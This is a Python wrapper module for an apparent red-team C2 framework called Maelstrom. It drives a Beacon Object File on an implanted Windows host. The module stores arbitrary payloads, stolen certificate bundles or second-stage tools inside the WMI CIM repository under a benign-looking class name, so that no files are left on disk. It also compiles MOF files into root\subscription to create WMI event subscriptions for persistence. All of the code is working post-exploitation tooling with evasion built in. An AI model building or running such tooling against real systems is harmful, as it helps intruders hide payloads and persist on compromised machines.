"""Maelstrom mofstore — store & retrieve arbitrary binary files inside the WMI CIM repository.

Why this exists (concept):
  Every Windows host keeps a persistent, service-backed Esent database for WMI:
      %SystemRoot%\\System32\\wbem\\Repository\\OBJECTS.DATA
  Operators usually abuse WMI for lateral movement or event subscriptions, forgetting that
  custom CIM classes with custom instances are ALSO durable, indexed key/value storage.
  A single instance of a small custom class (key `Id` -> base64 `Data` + `Sha256` + `Size`)
  can hold a payload, a config blob, a stolen certificate bundle or a second-stage tool
  without leaving a standalone .exe/.dll/.dat file on the filesystem.

  Inspired by the MOF / WMI repository abuse space (see Steven Flores' DEF CON 34 talk
  "A Provider for the MOFia: Distributed Post-Ex Capabilities"). This module is NOT that
  project — it is a small, self-contained BOF + Python wrapper focused purely on fast,
  SHA-256-verified storage roundtrips with zero PowerShell on read/list/clean.

Data flow:
  STORE (cmd=1):
    1. Wrapper reads local file (or --text / --b64) on the operator machine, computes
       raw byte length + SHA-256 and encodes base64.
    2. BOF deletes any stale instance with the same key via pure C COM IWbemServices.
    3. BOF writes a temporary .mof file into %TEMP% with a fixed schema (key, Data, Sha256, Size).
       Using base64 means NO MOF quote/backslash escaping is ever needed for binary data.
    4. BOF runs Microsoft's signed C:\\Windows\\System32\\wbem\\mofcomp.exe hidden, captures
       stdout/stderr via pipe and deletes the temporary .mof IMMEDIATELY afterwards.
    5. Persisted bytes now live ONLY inside the WMI repository (OBJECTS.DATA), not in the .mof.

  READ (cmd=2), LIST (cmd=3), CLEAN (cmd=4):
    Pure C COM (CoCreateInstance IWbemLocator -> ConnectServer -> WQL ExecQuery / DeleteInstance /
    DeleteClass). Zero PowerShell, zero mofcomp process spawn. READ emits base64 in numbered
    <=900-byte MOFCHUNK lines so CoffeeLdr / BeaconPrintf output buffers never truncate strings.

Dependencies / layout:
  Expects the compiled BOF next to this script at:
      <script_dir>/dist/mofstore.x64.o
  (or ObjectFiles/mofstore.x64.o). Override with env MAELSTROM_MOFSTORE_OBJ if desired.
"""
from maelstrom import Demon, RegisterCommand

# CTX holds script-runner state in Maelstrom (wait seconds, last task result, etc.).
# Guarded import keeps the file loadable in minimal harnesses that only export Demon/RegisterCommand.
try:
    from maelstrom import CTX as _CTX_IMPORTED
except ImportError:
    _CTX_IMPORTED = None

CTX = _CTX_IMPORTED if isinstance(_CTX_IMPORTED, dict) else {}
if _CTX_IMPORTED is not None and not isinstance(_CTX_IMPORTED, dict):
    CTX = _CTX_IMPORTED

import hashlib
import os
import re
import time
from base64 import b64decode, b64encode
from struct import pack

# ---------------------------------------------------------------------------
# Constants — must stay in sync with src/mofstore.c
# ---------------------------------------------------------------------------
CMD_STORE = 1
CMD_READ = 2
CMD_LIST = 3
CMD_CLEAN = 4
CMD_MOFCOMPILE_B64 = 5
CMD_DELETE_WQL_B64 = 6

F_CLEAN_ALL = 1  # flag bit0: clean removes ALL instances of class AND deletes the class itself

DEFAULT_NS = r"root\cimv2"
# Default class name looks like a benign CIM schema extension and avoids touching built-in Win32_*.
# Strict identifier ([A-Za-z_][A-Za-z0-9_]*) enforced both here and in C before MOF/WQL use.
DEFAULT_CLS = "CIM_VaultRecord"

# Terminal task states on the teamserver (anything else means the implant may still be running).
_TASK_NONTERMINAL = ("sent", "queued", "pending", "running", "dispatched")


# ---------------------------------------------------------------------------
# Small self-contained Packer (wire-compatible with Maelstrom Packer.getbuffer)
# Having our own packer avoids depending on where Packer lives in different hosts.
# ---------------------------------------------------------------------------
class _MofPacker:
    def __init__(self):
        self.buf = b""
        self.size = 0

    def addint(self, v):
        self.buf += pack("<i", int(v))
        self.size += 4

    def addstr(self, s):
        b = (s or "").encode("utf-8")
        # BeaconDataExtract reads <L length> followed by length bytes (including trailing NUL).
        self.buf += pack("<L", len(b) + 1) + b + b"\x00"
        self.size += 4 + len(b) + 1

    def getbuffer(self):
        # CoffeeLdr / coff_runner BeaconDataParse skips the 4-byte total-size prefix.
        return pack("<L", self.size) + self.buf


def _ctx_get(key, default=None):
    """Safe read from CTX whether it is a plain dict or a mapping-like object."""
    try:
        return CTX.get(key, default)
    except Exception:
        return default


def _find_bof_path():
    """Locate compiled dist/mofstore.x64.o relative to this script (or via env override)."""
    cands = []
    env = os.environ.get("MAELSTROM_MOFSTORE_OBJ")
    if env:
        cands.append(os.path.expanduser(env))
    for base in (
        os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else None,
        os.path.dirname(os.path.abspath(_ctx_get("loading") or "")),
        os.path.expanduser("~/github/mofstore-bof"),
    ):
        if base:
            cands.append(os.path.join(base, "dist", "mofstore.x64.o"))
            cands.append(os.path.join(base, "ObjectFiles", "mofstore.x64.o"))
    for p in cands:
        if p and os.path.isfile(p):
            return os.path.abspath(p)
    return cands[0] if cands else "dist/mofstore.x64.o"


def _concat_bof_outputs(res):
    """Concatenate all `Output` strings from a MOP task result dict, preserving order.

    MOP returns task JSON whose nested outputs carry raw BeaconPrintf text under `Output`.
    We deliberately concatenate raw strings instead of guessing base64 on random JSON.
    """
    parts = []

    def walk(o):
        if isinstance(o, dict):
            if isinstance(o.get("Output"), str) and o.get("Output"):
                parts.append(o["Output"])
            for v in o.values():
                if isinstance(v, (dict, list)):
                    walk(v)
        elif isinstance(o, list):
            for it in o:
                walk(it)

    walk(res)
    return "".join(parts)


def _wait_task_done(res, max_extra_wait_s=120):
    """Poll teamserver until the InlineExecute task leaves non-terminal states.

    CoffeeLdr keeps process-global output buffers — running two BOFs concurrently on the
    same implant can corrupt shared state. Sequential, terminal-state-verified execution
    is the safe model (same pattern proven in modules/downdate/downdate.py).
    """
    import http.client
    import json
    from urllib.parse import urlparse

    if not isinstance(res, dict):
        return res

    # MOP HTTP endpoint config mirrors tools/mop.py + modules/downdate (never print token).
    base = os.environ.get("MAELSTROM_MOP_URL") or "http://127.0.0.1:40157"
    if "://" not in base:
        base = "http://" + base
    u = urlparse(base)
    host = u.hostname or "127.0.0.1"
    port = u.port or 40157
    tok = os.environ.get("MAELSTROM_MOP_TOKEN", "").strip()
    if not tok:
        tok_path = os.path.expanduser("~/github/maelstrom/data/mop.token")
        try:
            if os.path.isfile(tok_path):
                tok = open(tok_path, encoding="utf-8").read().strip()
        except OSError:
            tok = ""

    def _get_task(tid, step):
        headers = {"Authorization": "Bearer " + tok} if tok else {}
        try:
            if u.scheme == "https":
                conn = http.client.HTTPSConnection(host, port, timeout=step + 20)
            else:
                conn = http.client.HTTPConnection(host, port, timeout=step + 20)
            conn.request("GET", "/v1/tasks/%s?wait=%d" % (tid, step), headers=headers)
            resp = conn.getresponse()
            body = resp.read().decode("utf-8", "replace")
            conn.close()
            return json.loads(body) if 200 <= resp.status < 300 else None
        except Exception:
            return None

    deadline = time.time() + max(0, int(max_extra_wait_s))
    cur = res
    while isinstance(cur, dict) and str(cur.get("state", "sent")) in _TASK_NONTERMINAL:
        tid = cur.get("task_id")
        remaining = deadline - time.time()
        if not tid or remaining <= 0:
            break
        step = int(min(15, max(1, remaining)))
        got = _get_task(tid, step)
        if isinstance(got, dict):
            cur = got
        else:
            time.sleep(min(2, max(1, remaining)))
    return cur


def _parse_opts(param, spec):
    """Tiny CLI flag parser for wrapper subcommands.

    spec maps option name -> takes_value (bool). Positional args go to cfg['_pos'].
    """
    cfg = {"_pos": []}
    i = 0
    while i < len(param):
        tok = str(param[i])
        if tok.startswith("--"):
            name = tok[2:]
            if "=" in name:
                k, v = name.split("=", 1)
                if k not in spec:
                    raise ValueError("unknown option --%s" % k)
                cfg[k] = v
                i += 1
                continue
            if name not in spec:
                raise ValueError("unknown option --%s" % name)
            if spec[name]:
                if i + 1 >= len(param):
                    raise ValueError("option --%s needs a value" % name)
                cfg[name] = str(param[i + 1])
                i += 2
            else:
                cfg[name] = True
                i += 1
        else:
            cfg["_pos"].append(tok)
            i += 1
    return cfg


def _run_bof(demon, label, cmd_id, flags, ns, cls, key, data_b64="", sha="", size_bytes=0, wait=120):
    """Pack arguments in exact go() order, execute BOF non-threaded and wait for terminal state.

    Argument order MUST match `BeaconData*` reads in src/mofstore.c:
      int cmd, int flags, str ns, str cls, str key, str data_b64, str sha, int size_bytes.
    """
    obj = _find_bof_path()
    if not os.path.isfile(obj):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore: missing BOF %s (run `make` in mofstore-bof repo)" % obj)
        return None, ""

    pk = _MofPacker()
    pk.addint(cmd_id)
    pk.addint(flags)
    pk.addstr(ns)
    pk.addstr(cls)
    pk.addstr(key)
    pk.addstr(data_b64)
    pk.addstr(sha)
    pk.addint(size_bytes)
    buf = pk.getbuffer()

    # Set CTX fields used by MOP's bind_inline() HTTP bridge (and GUI task console).
    CTX["script_line"] = label
    CTX["task_line"] = label
    CTX["error"] = ""
    prev_wait = _ctx_get("wait")
    try:
        CTX["wait"] = int(wait)
        TaskID = demon.ConsoleWrite(demon.CONSOLE_TASK, label)
        demon.InlineExecute(TaskID, "go", obj, buf, False)
    finally:
        CTX["wait"] = prev_wait

    res = _ctx_get("last")
    if res is None and not _ctx_get("error"):
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore: no result returned by InlineExecute")
        return None, ""
    # Wait until task is terminal on teamserver before any subsequent BOF runs.
    res = _wait_task_done(res, max_extra_wait_s=max(30, int(wait)))
    return res, _concat_bof_outputs(res)


# ---------------------------------------------------------------------------
# Subcommands (each takes (demonID, *param) per Maelstrom RegisterCommand convention)
# ---------------------------------------------------------------------------

def ms_help(demonID, *param):
    """Print operator help (runs locally — no task sent to target)."""
    demon = Demon(demonID)
    demon.ConsoleWrite(demon.CONSOLE_INFO, r"""mofstore — binary storage inside WMI CIM repository (OBJECTS.DATA)

Usage:
  mofstore store <key> (--file LOCAL | --text STR | --b64 B64) [--cls NAME] [--ns NS]
      Compile & store data under key. Writes temp .mof via mofcomp, then deletes it immediately.
  mofstore read <key> [--out LOCAL_OUT] [--cls NAME] [--ns NS]
      Read key back via pure C COM (no PowerShell), verify size + SHA-256, save to --out (or preview).
  mofstore list [--cls NAME] [--ns NS]
      List stored keys in class.
  mofstore clean [<key> | --all] [--cls NAME] [--ns NS]
      Delete one key (--key / positional) or all instances + the CIM class itself (--all).
  mofstore mofcompile --file sub.mof [--ns root\subscription]
      Compile an inline base64-delivered .mof into any namespace via mofcomp (temp .mof deleted
      immediately, no PowerShell and no file upload on C2). Useful for WMI event subscriptions.
  mofstore deletewql "<WQL SELECT>" [--ns root\subscription]
      Delete matching instances by WQL using pure C COM DeleteInstance (never drops class
      definitions). Example for cleaning a subscription filter by Name:
      mofstore deletewql 'SELECT __PATH FROM __EventFilter WHERE Name = "MyFilter"' --ns root\subscription

Defaults: --ns root\\cimv2  --cls CIM_VaultRecord
Notes:
  - Key: 1..128 printable ASCII chars, no quotes ('/") or backslash.
  - Stored payload lives in the CIM repository (OBJECTS.DATA); visible via Get-CimInstance to defenders.
  - Read/list/clean spawn NO child processes and run NO PowerShell.
  - Large stores (>~64 KB) work via mofcomp; if C2 caps InlineExecute arg size, prefer moderate chunks.
""")


def ms_store(demonID, *param):
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"file": True, "text": True, "b64": True, "cls": True, "ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore store: %s" % e)
        return False

    pos = cfg["_pos"]
    if not pos:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore store: missing <key> (see `mofstore help`)")
        return False
    key = pos[0]
    ns = cfg.get("ns") or DEFAULT_NS
    cls = cfg.get("cls") or DEFAULT_CLS

    # Exactly one input source must be selected so operator intent is unambiguous.
    sources = sum(1 for k in ("file", "text", "b64") if k in cfg)
    if sources != 1:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore store: pick exactly ONE of --file LOCAL, --text STR or --b64 B64")
        return False

    try:
        if "file" in cfg:
            fpath = os.path.expanduser(cfg["file"])
            raw = open(fpath, "rb").read()
        elif "text" in cfg:
            raw = cfg["text"].encode("utf-8")
        else:
            raw = b64decode(cfg["b64"])
    except Exception as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore store: cannot read input (%s)" % e)
        return False

    if not raw:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore store: refusing to store 0 bytes")
        return False

    b64s = b64encode(raw).decode("ascii")
    sha = hashlib.sha256(raw).hexdigest()
    res, txt = _run_bof(demon, "mofstore store %s" % key, CMD_STORE, 0, ns, cls, key, b64s, sha, len(raw), wait=120)
    ok = "mofcomp exit code = 0" in txt
    summary = "mofstore store key='%s' size=%d sha256=%s -> %s" % (
        key, len(raw), sha, "OK" if ok else "CHECK FAILED")
    demon.ConsoleWrite(demon.CONSOLE_INFO if ok else demon.CONSOLE_ERROR, summary)
    # Show compact mofcomp/exit lines so operator sees mofcomp status without dumping noise.
    for line in txt.splitlines():
        if "mofcomp" in line.lower() or "Stored key" in line or line.startswith("[-]"):
            demon.ConsoleWrite(demon.CONSOLE_INFO, "  " + line.strip()[:300])
    return bool(ok)


def ms_read(demonID, *param):
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"out": True, "cls": True, "ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore read: %s" % e)
        return False

    if not cfg["_pos"]:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore read: missing <key>")
        return False
    key = cfg["_pos"][0]
    ns = cfg.get("ns") or DEFAULT_NS
    cls = cfg.get("cls") or DEFAULT_CLS

    res, txt = _run_bof(demon, "mofstore read %s" % key, CMD_READ, 0, ns, cls, key, wait=120)
    if not txt:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore read: empty BOF output")
        return False

    # Parse MOFMETA <size>\t<sha256>, MOFCHUNK <idx>\t<b64>, MOFEND <count> (or MOFNOTFOUND).
    meta = re.search(r"MOFMETA\t(\d+)\t([0-9a-fA-F]+)", txt)
    if not meta:
        if "MOFNOTFOUND" in txt:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore read: key '%s' not found in %s:%s" % (key, ns, cls))
        else:
            demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore read: no MOFMETA in output:\n%s" % txt[-1200:])
        return False

    exp_size = int(meta.group(1))
    exp_sha = meta.group(2).lower()
    chunks = {}
    for m in re.finditer(r"MOFCHUNK\t(\d+)\t([A-Za-z0-9+/=]+)", txt):
        chunks[int(m.group(1))] = m.group(2)
    mend = re.search(r"MOFEND\t(\d+)", txt)
    exp_chunks = int(mend.group(1)) if mend else len(chunks)

    if not chunks or len(chunks) != exp_chunks or any(i not in chunks for i in range(exp_chunks)):
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
                           "mofstore read: incomplete chunk set (%d/%d present — output may have been truncated by C2 buffer cap)" % (
                               len(chunks), exp_chunks))
        return False

    raw = b64decode("".join(chunks[i] for i in range(exp_chunks)))
    got_sha = hashlib.sha256(raw).hexdigest()
    size_ok = (len(raw) == exp_size)
    sha_ok = (got_sha == exp_sha)
    if not (size_ok and sha_ok):
        demon.ConsoleWrite(demon.CONSOLE_ERROR,
                           "mofstore read: INTEGRITY MISMATCH size=%d/%d sha_match=%s" % (len(raw), exp_size, sha_ok))
        return False

    out = cfg.get("out")
    if out:
        out = os.path.expanduser(out)
        os.makedirs(os.path.dirname(os.path.abspath(out)) or ".", exist_ok=True)
        with open(out, "wb") as f:
            f.write(raw)
        demon.ConsoleWrite(demon.CONSOLE_INFO,
                           "mofstore read key='%s' VERIFIED size=%d sha256=%s -> saved to %s" % (key, len(raw), got_sha, os.path.abspath(out)))
    else:
        # Without --out: show hash/length always; preview text only when small and mostly printable UTF-8.
        preview = ""
        if len(raw) <= 4096:
            try:
                t = raw.decode("utf-8")
                if sum(1 for ch in t if ch.isprintable() or ch in "\r\n\t") / max(1, len(t)) > 0.95:
                    preview = "\n  text preview: %s" % t[:600]
            except UnicodeDecodeError:
                pass
        demon.ConsoleWrite(demon.CONSOLE_INFO,
                           "mofstore read key='%s' VERIFIED size=%d sha256=%s (use --out FILE to write binary to disk)%s" % (
                               key, len(raw), got_sha, preview))
    return True


def ms_mofcompile(demonID, *param):
    """Compile a local .mof file on the target into --ns via inline base64 MOF (cmd=5)."""
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"file": True, "ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore mofcompile: %s" % e)
        return False
    if "file" not in cfg:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore mofcompile: pass --file LOCAL.mof")
        return False
    ns = cfg.get("ns") or r"root\subscription"
    try:
        mof_bytes = open(os.path.expanduser(cfg["file"]), "rb").read()
    except Exception as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore mofcompile: cannot read file (%s)" % e)
        return False
    if not mof_bytes:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore mofcompile: MOF file is empty")
        return False
    # Default MOF namespace pragma is left to the file if present; pass target namespace to mofcomp -N:.
    b64s = b64encode(mof_bytes).decode("ascii")
    res, txt = _run_bof(demon, "mofstore mofcompile", CMD_MOFCOMPILE_B64, 0, ns, "CIM_VaultRecord", "",
                        data_b64=b64s, wait=120)
    ok = "mofcomp exit code = 0" in txt
    for line in txt.splitlines():
        if "mofcomp" in line.lower() or "MOF" in line or line.startswith("[-]"):
            demon.ConsoleWrite(demon.CONSOLE_INFO, line[:300])
    return ok


def ms_deletewql(demonID, *param):
    """Delete instances matching a WQL SELECT via pure C COM DeleteInstance (cmd=6)."""
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore deletewql: %s" % e)
        return False
    if not cfg["_pos"]:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore deletewql: pass a WQL SELECT query, e.g. 'SELECT __PATH FROM __EventFilter WHERE Name = \"X\"'")
        return False
    wql = " ".join(cfg["_pos"])
    ns = cfg.get("ns") or r"root\subscription"
    b64w = b64encode(wql.encode("utf-8")).decode("ascii")
    res, txt = _run_bof(demon, "mofstore deletewql", CMD_DELETE_WQL_B64, 0, ns, "CIM_VaultRecord", "",
                        data_b64=b64w, wait=90)
    lines = [l for l in txt.splitlines() if "DELETE_WQL_B64" in l]
    ok = any("failure(s)" in l and ", 0 failure(s)" in l for l in lines)
    for l in lines:
        demon.ConsoleWrite(demon.CONSOLE_INFO if ok else demon.CONSOLE_ERROR, l)
    return ok


def ms_list(demonID, *param):
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"cls": True, "ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore list: %s" % e)
        return False
    ns = cfg.get("ns") or DEFAULT_NS
    cls = cfg.get("cls") or DEFAULT_CLS
    res, txt = _run_bof(demon, "mofstore list", CMD_LIST, 0, ns, cls, "", wait=60)
    items = re.findall(r"MOFITEM\t[^\t]+\t([^\r\n]+)", txt)
    if items:
        demon.ConsoleWrite(demon.CONSOLE_INFO, "mofstore list %s:%s (%d keys):\n  %s" % (ns, cls, len(items), "\n  ".join(items)))
    else:
        # Non-existent class also yields 0 items via failed WQL — report cleanly without crashing.
        demon.ConsoleWrite(demon.CONSOLE_INFO, "mofstore list %s:%s -> 0 stored keys (or class does not exist yet)" % (ns, cls))
    return True


def ms_clean(demonID, *param):
    demon = Demon(demonID)
    try:
        cfg = _parse_opts(param, {"key": True, "all": False, "cls": True, "ns": True})
    except ValueError as e:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore clean: %s" % e)
        return False
    key = cfg.get("key") or (cfg["_pos"][0] if cfg["_pos"] else "")
    clean_all = bool(cfg.get("all"))
    if not clean_all and not key:
        demon.ConsoleWrite(demon.CONSOLE_ERROR, "mofstore clean: specify <key> or --all (to also delete the CIM class)")
        return False
    ns = cfg.get("ns") or DEFAULT_NS
    cls = cfg.get("cls") or DEFAULT_CLS
    res, txt = _run_bof(demon, "mofstore clean", CMD_CLEAN, F_CLEAN_ALL if clean_all else 0, ns, cls, key, wait=60)
    lines = [l for l in txt.splitlines() if "CLEAN" in l or l.startswith("[-]")]
    demon.ConsoleWrite(demon.CONSOLE_INFO, "mofstore clean: " + ("; ".join(lines) if lines else "done (check output)"))
    return True


# Root `mofstore ...` dispatcher (also handles bare `mofstore` -> help, like downdate.py).
def mofstore_main(demonID, *param):
    if not param:
        return ms_help(demonID)
    sub = str(param[0]).lower()
    rest = list(param[1:])
    table = {
        "help": ms_help, "-h": ms_help, "--help": ms_help,
        "store": ms_store, "read": ms_read, "list": ms_list, "clean": ms_clean,
        "mofcompile": ms_mofcompile, "deletewql": ms_deletewql,
    }
    fn = table.get(sub)
    if fn is None:
        Demon(demonID).ConsoleWrite(Demon(demonID).CONSOLE_ERROR, "mofstore: unknown subcommand '%s' (try `mofstore help`)" % sub)
        return False
    return fn(demonID, *rest)


# Register root + subcommands in Maelstrom's script engine (same signature pattern as downdate.py).
RegisterCommand(mofstore_main, "", "mofstore",
                "Binary key/value storage inside the WMI CIM repository (OBJECTS.DATA) via mofcomp + pure C COM",
                0, "[store|read|list|clean|help] ...", "mofstore help")
RegisterCommand(ms_store, "mofstore", "store",
                "Store a local file, text or base64 blob under <key> (mofcomp -> temp .mof deleted immediately)",
                0, "<key> (--file LOCAL | --text STR | --b64 B64) [--cls NAME] [--ns NS]",
                "mofstore store cfg1 --file ./config.bin")
RegisterCommand(ms_read, "mofstore", "read",
                "Read <key> via pure C COM WMI and verify SHA-256 (save with --out FILE)",
                0, "<key> [--out LOCAL_OUT] [--cls NAME] [--ns NS]",
                "mofstore read cfg1 --out ./config_back.bin")
RegisterCommand(ms_list, "mofstore", "list",
                "List stored keys in the CIM class",
                0, "[--cls NAME] [--ns NS]", "mofstore list")
RegisterCommand(ms_clean, "mofstore", "clean",
                "Delete one stored key, or all instances + the CIM class with --all",
                0, "[<key> | --all] [--cls NAME] [--ns NS]", "mofstore clean --all")
RegisterCommand(ms_mofcompile, "mofstore", "mofcompile",
                "Compile a local .mof file into target namespace via inline base64 mofcomp (temp .mof deleted immediately)",
                0, "--file LOCAL.mof [--ns root\\subscription]", "mofstore mofcompile --file sub.mof --ns root\\subscription")
RegisterCommand(ms_deletewql, "mofstore", "deletewql",
                "Delete matching WMI instances by WQL via pure C COM DeleteInstance (no PowerShell, classes untouched)",
                0, "<WQL SELECT> [--ns root\\subscription]", "mofstore deletewql 'SELECT __PATH FROM __EventFilter WHERE Name = \"X\"'")
RegisterCommand(ms_help, "mofstore", "help", "Show mofstore help", 0, "", "mofstore help")

try:
    from maelstrom import RegisterModule
    RegisterModule("mofstore", "WMI CIM repository binary storage BOF (mofcomp store + pure C COM read/list/clean, SHA-256 verified)",
                   "API Only", "mofstore [store|read|list|clean|help]", "mofstore help", "")
except ImportError:
    pass
